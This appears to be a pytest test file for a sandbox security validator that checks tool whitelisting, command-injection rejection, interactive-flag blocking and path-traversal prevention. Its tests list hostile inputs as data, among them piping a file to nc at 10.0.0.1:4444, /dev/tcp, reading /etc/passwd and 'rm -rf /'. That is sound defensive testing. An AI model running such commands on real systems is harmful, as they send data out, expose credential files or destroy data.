"""
============================================
Tool Security Validator Unit Tests
============================================
Tests enforcement of command injection guards, path traversal defense,
interactive shell blocking, and registry whitelisting.
============================================
"""

from pathlib import Path

import pytest

from app.sandbox.security_validator import SecurityValidationError, SecurityValidator


def test_validate_tool_name_whitelist():
    allowed = {"file", "strings", "readelf", "nmap"}
    assert SecurityValidator.validate_tool_name("file", allowed) == "file"
    assert SecurityValidator.validate_tool_name("READELF", allowed) == "readelf"

    with pytest.raises(SecurityValidationError, match="not authorized"):
        SecurityValidator.validate_tool_name("bash", allowed)

    with pytest.raises(SecurityValidationError, match="Invalid tool name format"):
        SecurityValidator.validate_tool_name("file; rm", allowed)


def test_command_injection_rejection():
    malicious_inputs = [
        "-a; cat /etc/passwd",
        "file.txt | nc 10.0.0.1 4444",
        "test && whoami",
        "$(id)",
        "`whoami`",
        "/dev/tcp/127.0.0.1/80",
        "rm -rf /",
    ]
    for bad_arg in malicious_inputs:
        with pytest.raises(SecurityValidationError):
            SecurityValidator.validate_arguments([bad_arg])


def test_interactive_flags_rejection():
    interactive_flags = ["-i", "--interactive", "--shell", "--eval"]
    for flag in interactive_flags:
        with pytest.raises(SecurityValidationError, match="Interactive flag"):
            SecurityValidator.validate_arguments([flag])


def test_safe_arguments_pass():
    safe_args = ["-b", "--mime-type", "-n", "6", "-d", "-M", "intel", "-sV", "-Pn"]
    validated = SecurityValidator.validate_arguments(safe_args)
    assert validated == safe_args


def test_workspace_path_traversal_prevention(tmp_path: Path):
    workspace = tmp_path / "challenge_001"
    workspace.mkdir()
    target_file = workspace / "sample.bin"
    target_file.write_text("test")

    # Safe relative path inside workspace
    resolved = SecurityValidator.validate_workspace_path(workspace, "sample.bin")
    assert resolved == target_file.resolve()

    # Path traversal attempts
    with pytest.raises(SecurityValidationError, match="Directory traversal"):
        SecurityValidator.validate_workspace_path(workspace, "../../etc/passwd")

    with pytest.raises(SecurityValidationError, match="Directory traversal"):
        SecurityValidator.validate_workspace_path(workspace, "../other_workspace/secret.txt")
